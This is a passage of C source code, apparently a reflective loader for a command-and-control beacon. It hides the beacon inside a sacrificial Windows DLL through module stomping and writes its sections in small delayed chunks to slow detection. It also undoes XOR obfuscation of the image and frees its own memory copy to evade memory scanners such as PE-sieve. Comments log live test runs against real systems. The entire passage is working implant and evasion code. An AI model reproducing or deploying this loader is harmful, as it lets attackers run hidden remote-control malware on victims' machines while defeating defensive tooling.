     * the test the x64 beacon did not start there at all (every candidate
     * skipped, the loader back with 0; measured on that system,
     * 2026-12-18). The first live round of this
     * (2026-12-06) had a 32-bit file in the x64 list, picked without the
     * machine test: it mapped, the beacon died at once, and the candidate
     * checks below now ask for the machine and for every page of the span
     * committed. The same round showed AuthFWSnapin.dll (in the x86 list
     * from the start) has a hole at +0x1000 too: it was never reached
     * while the first fit was taken, and it is out of the list now. */
    {
        DWORD seed = nth->FileHeader.PointerToSymbolTable;
        DWORD first = 0;
        DWORD window;
        DWORD pick;
        int j;

        while (first < BW_HOSTS && bw_host_size((int)first) < size_of_image)
            first++;
        window = BW_HOSTS - first;
        if (window > BW_FIT)
            window = BW_FIT;
        if (window == 0) {
            /* nothing in the table is big enough: try them all, smallest first */
            first = 0;
            window = BW_HOSTS;
        }
        pick = first + seed % window;
        for (j = 0; j < BW_HOSTS && sc_base == NULL; j++) {
            unsigned short wname[24];
            QWORD * wq = (QWORD *)wname;
            unsigned char * cand;
            IMAGE_NT_HEADERS * cand_nth;
            MEMORY_BASIC_INFORMATION mbi;
            HMODULE h;
            DWORD cand_soi;

            k = (int)((pick + (DWORD)j) % BW_HOSTS);
            wq[0] = 0; wq[1] = 0; wq[2] = 0; wq[3] = 0; wq[4] = 0; wq[5] = 0;
#if defined(_M_X64)
            if (k == 0) {        /* UIRibbonRes.dll      0x0ce000, nocfg, 2 sections */
                wq[0] = 0x0069005200490055ULL; wq[1] = 0x006E006F00620062ULL;
                wq[2] = 0x002E007300650052ULL; wq[3] = 0x0000006C006C0064ULL;
            } else if (k == 1) { /* shellstyle.dll       0x11c000, nocfg, 2 sections */
                wq[0] = 0x006C006500680073ULL; wq[1] = 0x007900740073006CULL;
                wq[2] = 0x0064002E0065006CULL; wq[3] = 0x00000000006C006CULL;
            } else {             /* spwizimg.dll         0x598000, nocfg, 2 sections */
                wq[0] = 0x0069007700700073ULL; wq[1] = 0x0067006D0069007AULL;
                wq[2] = 0x006C006C0064002EULL; wq[3] = 0x0000000000000000ULL;
            }
#else
            if (k == 0) {        /* msjetoledb40.dll     0x083000, nocfg */
                wq[0] = 0x0065006A0073006DULL; wq[1] = 0x0065006C006F0074ULL;
                wq[2] = 0x0030003400620064ULL; wq[3] = 0x006C006C0064002EULL;
                wq[4] = 0x0000000000000000ULL;
            } else if (k == 1) { /* ir50_qcoriginal.dll   0x08b000, nocfg */
                wq[0] = 0x0030003500720069ULL; wq[1] = 0x006F00630071005FULL;
                wq[2] = 0x0069006700690072ULL; wq[3] = 0x002E006C0061006EULL;
                wq[4] = 0x0000006C006C0064ULL;
            } else if (k == 2) { /* msrepl40.dll         0x09e000, nocfg */
                wq[0] = 0x006500720073006DULL; wq[1] = 0x00300034006C0070ULL;
                wq[2] = 0x006C006C0064002EULL; wq[3] = 0x0000000000000000ULL;
            } else if (k == 3) { /* mswstr10.dll         0x0a1000, nocfg */
                wq[0] = 0x007300770073006DULL; wq[1] = 0x0030003100720074ULL;
                wq[2] = 0x006C006C0064002EULL; wq[3] = 0x0000000000000000ULL;
            } else {             /* shellstyle.dll       0x11c000, nocfg */
                wq[0] = 0x006C006500680073ULL; wq[1] = 0x007900740073006CULL;
                wq[2] = 0x0064002E0065006CULL; wq[3] = 0x00000000006C006CULL;
            }
#endif
            wname[23] = 0;

            if (bw_find_module(wname) != 0)
                continue;

            h = pLLW(wname, NULL, DONT_RESOLVE_DLL_REFERENCES);
            if (h == NULL)
                continue;
            cand = (unsigned char *)h;
            if (cand == flat) {
                if (pFL) pFL(h);
                continue;
            }
            cand_nth = (IMAGE_NT_HEADERS *)(cand + *(DWORD *)(cand + 0x3C));
            if (*(DWORD *)cand_nth != IMAGE_NT_SIGNATURE
                || cand_nth->FileHeader.Machine != BW_MACHINE
                || cand_nth->OptionalHeader.Magic != BW_OPT_MAGIC) {
                if (pFL) pFL(h);
                continue;
            }
            cand_soi = cand_nth->OptionalHeader.SizeOfImage;
            if (cand_soi < size_of_image
                || bw_host_instrumented(cand, cand_nth, cand_soi)) {
                if (pFL) pFL(h);
                continue;
            }
            /* every page the beacon will cover has to be committed in this
             * mapping already: the pages are made writable with VirtualProtect
             * below, which needs them committed, and nothing can commit a page
             * inside an image - a DLL whose sections leave a hole keeps that
             * hole MEM_RESERVE */
            {
                unsigned char * q = cand;
                int solid = 1;
                while (q < cand + size_of_image) {
                    if (!pVQ(q, &mbi, sizeof(mbi))
                        || mbi.State != MEM_COMMIT
                        || mbi.AllocationBase != cand
                        || (mbi.Protect & (PAGE_NOACCESS | PAGE_GUARD)) != 0) {
                        solid = 0;
                        break;
                    }
                    q = (unsigned char *)mbi.BaseAddress + mbi.RegionSize;
                }
                if (!solid) {
                    if (pFL) pFL(h);
                    continue;
                }
            }
            sc_base = cand;
            sc_span = cand_soi;
        }
    }
    if (sc_base == NULL || sc_base == flat)
        return 0;

    /* Flip every committed page covering [base, base+SizeOfImage) to RW.
     * VirtualProtect on a span larger than one region fails silently and
     * leaves the original RX/R/RW mix, so walk with VirtualQuery. */
    {
        unsigned char * p = sc_base;
        unsigned char * end = sc_base + size_of_image;
        while (p < end) {
            MEMORY_BASIC_INFORMATION mbi;
            DWORD oldp = 0;
            SIZE_T chunk;
            if (!pVQ(p, &mbi, sizeof(mbi)))
                return 0;
            chunk = (SIZE_T)((unsigned char *)mbi.BaseAddress + mbi.RegionSize - p);
            if (p + chunk > end)
                chunk = (SIZE_T)(end - p);
            if (!pVP(p, chunk, PAGE_READWRITE, &oldp))
                return 0;
            p += chunk;
        }
    }

    bw_zero(sc_base, size_of_image);
    /* C-56 stage drip-loading (4.12 rdll_use_driploading): the TS patches
     * enable+delay into the DRIPC201 marker (beacon .data, see
     * datastore.cpp g_stage_drip); honor it by writing section data in
     * 0x1000-byte drizzles with delay-ms sleeps (xuanxuan0/DripLoader).
     * Zeroed marker / pre-C-56 stage = plain whole-section copies. */
    {
        DWORD file_len = 0, drip_ms = 0;
        BW_NO_VECTOR
        for (i = 0; i < nsec; i++) {
            DWORD endr = sec[i].PointerToRawData + sec[i].SizeOfRawData;
            if (endr > file_len) file_len = endr;
        }
        BW_NO_VECTOR
        for (i = 0; i + 16 <= file_len; i += 4) {
            if (*(DWORD *)(flat + i) == 0x50495244UL /* "DRIP" */
                && *(DWORD *)(flat + i + 4) == 0x31303243UL /* "C201" */
                && *(DWORD *)(flat + i + 8) != 0) {
                drip_ms = *(DWORD *)(flat + i + 12);
                break;
            }
        }
        bw_copy(sc_base, flat, nth->OptionalHeader.SizeOfHeaders);
        for (i = 0; i < nsec; i++) {
            DWORD left, j, n;
            if (sec[i].SizeOfRawData == 0)
                continue;
            left = sec[i].SizeOfRawData;
            j = 0;
            while (left > 0) {
                n = (drip_ms && left > 0x1000) ? 0x1000 : left;
                bw_copy(sc_base + sec[i].VirtualAddress + j,
                        flat + sec[i].PointerToRawData + j, n);
                j += n;
                left -= n;
                if (drip_ms && left > 0 && pSleep != NULL)
                    pSleep(drip_ms);
            }
        }
    }
    /* .stage.obfuscate, undone on the mapped copy (bw_unxor): the executable
     * sections except this function's own BW_LOADER_BYTES at the export
     * entry, the section names in the header, the export directory's names.
     * The import names are undone by bw_fill_iat. Before the relocations:
     * they patch bytes in their final form (x86 keeps switch tables in
     * .text). */
    if (xkey != NULL) {
        DWORD exp_rva = nth->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
        for (i = 0; i < nsec; i++) {
            unsigned char * dst = sc_base + sec[i].VirtualAddress;
            DWORD n = sec[i].SizeOfRawData;
            unsigned int j;
            if (n != 0 && (sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) != 0) {
                if (entry_rva >= sec[i].VirtualAddress && entry_rva - sec[i].VirtualAddress < n) {
                    SIZE_T a = (SIZE_T)(entry_rva - sec[i].VirtualAddress);
                    bw_unxor(dst, a, xkey, 0);
                    if (a + BW_LOADER_BYTES < n)
                        bw_unxor(dst + a + BW_LOADER_BYTES, n - a - BW_LOADER_BYTES, xkey, a + BW_LOADER_BYTES);
                } else {
                    bw_unxor(dst, n, xkey, 0);
                }
            }
            /* its name: eight bytes at most, whatever sits behind them */
            dst = sc_base + ((SIZE_T)(unsigned char *)(sec + i) - (SIZE_T)flat);
            BW_NO_VECTOR
            for (j = 0; j < 8 && dst[j] != 0; j++)
                dst[j] = (unsigned char)(dst[j] ^ xkey[j & 3]);
        }
        if (exp_rva != 0 && exp_rva + sizeof(IMAGE_EXPORT_DIRECTORY) <= size_of_image) {
            IMAGE_EXPORT_DIRECTORY * ed = (IMAGE_EXPORT_DIRECTORY *)(sc_base + exp_rva);
            DWORD * names = (DWORD *)(sc_base + ed->AddressOfNames);
            DWORD nnames = ed->NumberOfNames;
            if (ed->Name != 0 && ed->Name < size_of_image)
                bw_unxor_name(sc_base + ed->Name, xkey);
            for (i = 0; i < nnames && i < 4096; i++) {
                if (names[i] != 0 && names[i] < size_of_image)
                    bw_unxor_name(sc_base + names[i], xkey);
            }
        }
    }
    if (!bw_process_reloc(sc_base, size_of_image))
        return 0;
    if (!bw_fill_iat(sc_base, pLoadLibraryA, pGetProcAddress, xkey))
        return 0;

    for (i = 0; i < nsec; i++) {
        DWORD prot, oldp = 0, chars = sec[i].Characteristics;
        SIZE_T psz = sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize : sec[i].SizeOfRawData;
        if (chars & 0x20000000)
            prot = PAGE_EXECUTE_READ;
        else if (chars & 0x80000000)
            prot = PAGE_READWRITE;
        else
            prot = PAGE_READONLY;
        pVP(sc_base + sec[i].VirtualAddress, psz, prot, &oldp);
    }
    {
        DWORD oldp = 0;
        pVP(sc_base, nth->OptionalHeader.SizeOfHeaders, PAGE_READONLY, &oldp);
    }
    /* Anything past the overlay is leftover original code of the
     * sacrificial DLL. Make it NOACCESS so a stray jump cannot execute
     * it (the previous dump's RIP was leftover xpsservices at +0x1cfa89). */
    if (sc_span > size_of_image) {
        unsigned char * p = sc_base + size_of_image;
        unsigned char * end = sc_base + sc_span;
        while (p < end) {
            MEMORY_BASIC_INFORMATION mbi;
            DWORD oldp = 0;
            SIZE_T chunk;
            if (!pVQ(p, &mbi, sizeof(mbi)))
                break;
            chunk = (SIZE_T)((unsigned char *)mbi.BaseAddress + mbi.RegionSize - p);
            if (p + chunk > end)
                chunk = (SIZE_T)(end - p);
            pVP(p, chunk, PAGE_NOACCESS, &oldp);
            p += chunk;
        }
    }

    if (pFlush && pGetCur)
        pFlush(pGetCur(), NULL, 0);

    /* AddressOfEntryPoint is DllMainCRTStartup, not our DllMain. The CRT
     * only creates its heap / runs initializers on DLL_PROCESS_ATTACH; a
     * first call with reason 4 (the previous dump) left the heap handle
     * NULL and ntdll crashed on `cmp [rbx+10h], 0DDEEDDEEh` with rbx=0.
     * Official UDRL does PROCESS_ATTACH inside the loader and returns the
     * EP so the DOS stub can call reason 4; we do both here because our
     * DllMain starts the beacon loop on reason 4 and must not return.
     *
     * Container handoff: reason 4's parameter points at this stack struct
     * (alive for as long as dllmain runs - the loader frame below it on
     * this same thread never unwinds). The beacon frees the container's
     * decode allocation from inside DllMain: by then it executes from
     * sc_base and the loader code in `flat` is dead (the return address
     * into it is never popped), so releasing it leaves no full PE copy of
     * us in memory (the PE-sieve "Implanted PE" finding). The struct
     * carries the ALLOCATION base, not `flat` itself - VirtualFree with
     * MEM_RELEASE needs the base or it silently fails. */
    /* AddressOfEntryPoint is DllMainCRTStartup, not our DllMain - unless the
     * profile moved it (.stage.entry_point): the team server then parks the
     * real one in LoaderFlags and sets IMAGE_FILE_SYSTEM (0x1000) in the
     * characteristics (PEEditor.setEntryPoint), and the stock flow reads it
     * back from there. Read it the same way: taken from the field alone, the
     * x64 beacon went into the INT3 wall (0x80000003) and the x86 one into
     * an access violation - raw-first step 3, _re/stageopts_live.py s3b. */
    entry = nth->OptionalHeader.AddressOfEntryPoint;
    if ((nth->FileHeader.Characteristics & 0x1000) != 0)
        entry = nth->OptionalHeader.LoaderFlags;
    if (entry == 0 || entry >= size_of_image)
        return 0;
    dllmain = (BW_DLLMAIN)(sc_base + entry);
#if defined(BW_UDRL_USER_DATA_DELIVER) && defined(_M_X64)
    /* 4.9 Beacon User Data: deliver a 32-byte custom buffer with reason
     * 0x0d BEFORE the standard PROCESS_ATTACH - the official contract.
     * Layout must mirror beacon USER_DATA_UD byte-for-byte: syscalls is
     * an EMBEDDED {entries ptr, count, pad} struct, NOT a bare pointer -
     * customData lives at offset 24 and sizeof == 56 (the first delivery
     * attempt used a pointer field, put custom at 16, and the handler
     * copied from 24: marker bytes + stack garbage, never contiguous).
     * Four volatile QWORD stores (volatile defeats XMM vectorization into
     * .rdata; the bake carries only .text); values are LITTLE-ENDIAN so
     * the in-memory buffer reads as the marker string.
     * Build with /DBW_UDRL_USER_DATA_DELIVER=1 to enable. x64 only: the
     * struct layout is the 64-bit one. */
    {
        struct {
            unsigned int length;
            unsigned int version;
            struct { void * entries; unsigned int count; } syscalls;
            char custom[32];
        } ud;
        volatile unsigned long long * dst;
        ud.length = (unsigned int)sizeof(ud);
        ud.version = 1;
        ud.syscalls.entries = NULL;
        ud.syscalls.count = 0;
        dst = (volatile unsigned long long *)ud.custom;
        *dst++ = 0x3332313044553350ULL;
        *dst++ = 0x4241393837363534ULL;
        *dst++ = 0x4A49484746454443ULL;
        *dst++ = 0x5958504F4E4D4C4BULL;
        dllmain((void *)sc_base, 0x0d, &ud);
    }
#endif
    dllmain((void *)sc_base, DLL_PROCESS_ATTACH, lpParameter);
    {
        struct { DWORD magic; void *alloc; } ho;
        MEMORY_BASIC_INFORMATION mbi;
        ho.magic = 0x46435742UL; /* 'BWCF' */
        ho.alloc = (void *)flat;
        if (pVQ(flat, &mbi, sizeof(mbi)) && mbi.AllocationBase != NULL)
            ho.alloc = mbi.AllocationBase;
        dllmain((void *)sc_base, 4, &ho);
    }
    if (pET != NULL)
        pET(0);
    return (ULONG_PTR)(DWORD_PTR)sc_base;
}

#pragma code_seg()
